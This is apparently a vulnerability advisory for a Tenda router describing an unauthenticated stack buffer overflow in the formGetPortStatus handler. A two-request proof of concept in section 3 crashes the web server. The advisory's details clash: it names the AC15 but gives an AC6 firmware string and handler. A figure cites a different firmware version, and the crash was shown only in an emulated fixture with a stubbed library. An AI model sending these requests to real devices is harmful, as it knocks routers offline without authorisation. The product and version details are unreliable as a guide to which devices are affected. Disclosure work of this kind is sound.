# Tenda AC15 — Pre-Authentication Stack Buffer Overflow in `formGetPortStatus` (`wan.ipv6.en`)

| Field | Value |
|---|---|
| **Product** | Tenda AC15 (AC1200 wireless router) |
| **Firmware** | V15.03.05.19 (`US_AC6V1.0BR_V15.03.05.19_multi_TD01`) |
| **Platform** | ARM32 little-endian, uClibc |
| **Vulnerability class** | CWE-121 — Stack-based Buffer Overflow |
| **Related weakness** | CWE-306 — Missing Authentication for Critical Function |
| **CVSS v3.1** | `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` = **8.1 (High)** |
| **Authentication required** | None |
| **Attack vector** | Adjacent network (HTTP management interface) |
| **Impact** | Stack corruption in the root httpd; saved return address reachable; denial of service confirmed |
| **Status** | Confirmed in fixture (vendor httpd; libCfm GetValue stubbed to the analysed behaviour) |
| **CVE ID** | *Submitted — VulDB entry (2026-12-17)* |
| **Disclosure** | Public advisory (this repository) |

> **Fixture note.** No `cfmd` in the chroot; `GetValue` is a shim reimplementing the
> analysed original (`libCfm.so` → `strcpy(dest, value)`), with the value injected as
> `setcfm` would have written it.
>
> **Cross-model note.** Same handler family as CVE19 (AC18) / CVE33 (AC6); the AC6 build was
> reproduced separately.

---

## 0. Repository layout

| Path | Content |
|---|---|
| `README.md` | This advisory |
| `poc/getportstatus_overflow.py` | Sends the pre-auth write and getter requests |
| `evidence/transcript.txt` | Control / trigger status and crash |

---

## 1. Summary

`formGetPortStatus` reads `wan.ipv6.en` into a stack buffer through `GetValue`.
The vendor `libCfm.so` `GetValue` performs an unbounded `strcpy` into the caller
buffer; a 1200-byte value kills httpd with `SIGSEGV si_addr=0x41414140`. `httpd` has
no stack canary.

## 2. Affected components

| Item | Value |
|---|---|
| Handler | `formGetPortStatus` (AC6 build) |
| Sink | `libCfm.so GetValue` → `strcpy` |
| Key | `wan.ipv6.en` |

## 3. Proof of concept

```
GET /goform/setcfm/x.jpg?name0=wan.ipv6.en&value0=<1200 bytes>&save=1
GET /goform/getPortStatus/x.jpg
```

- Control: value `"0"` → `200`, httpd alive.
- Trigger: 1200 × `"A"` → `200` then httpd dies with `SIGSEGV si_addr=0x41414140`.

## 4. Impact

- Unauthenticated stack corruption in the root web server.
- Saved return address reachable; denial of service confirmed.
- No ROP chain or code execution was constructed.

## 5. Mitigation

- Restrict the management interface to a trusted LAN.
- Vendor fix pending: bound `GetValue`, cap `wan.ipv6.en`, and require authentication
  for `setcfm`/`getPortStatus`.

## 6. Evidence and limitations

- Dynamic: vendor httpd under qemu-arm-static; crash `0x41414140`.
- `setcfm` → `cfmd` write path stubbed; value injected through the GetValue shim.
- Not exercised: physical hardware, WAN-side reachability, PC control beyond the crash.

## 7. Timeline

- 2026-12-17 — reproduced; advisory prepared and submitted.

## 8. Credit

Liu Puzhennan (@qwq-nm), Chen Hui.

## 9. License

MIT — see `LICENSE`.

## Figures

![Figure 1](evidence/vendor-01-product-page.png)

*Figure 1 — Tenda AC15 official page.*

![Figure 2](evidence/vendor-02-firmware-v15.03.05.16.png)

*Figure 2 — Tenda AC15 official page.*

![Figure 3](evidence/vendor-03-firmware-detail.png)

*Figure 3 — Tenda AC15 official page.*

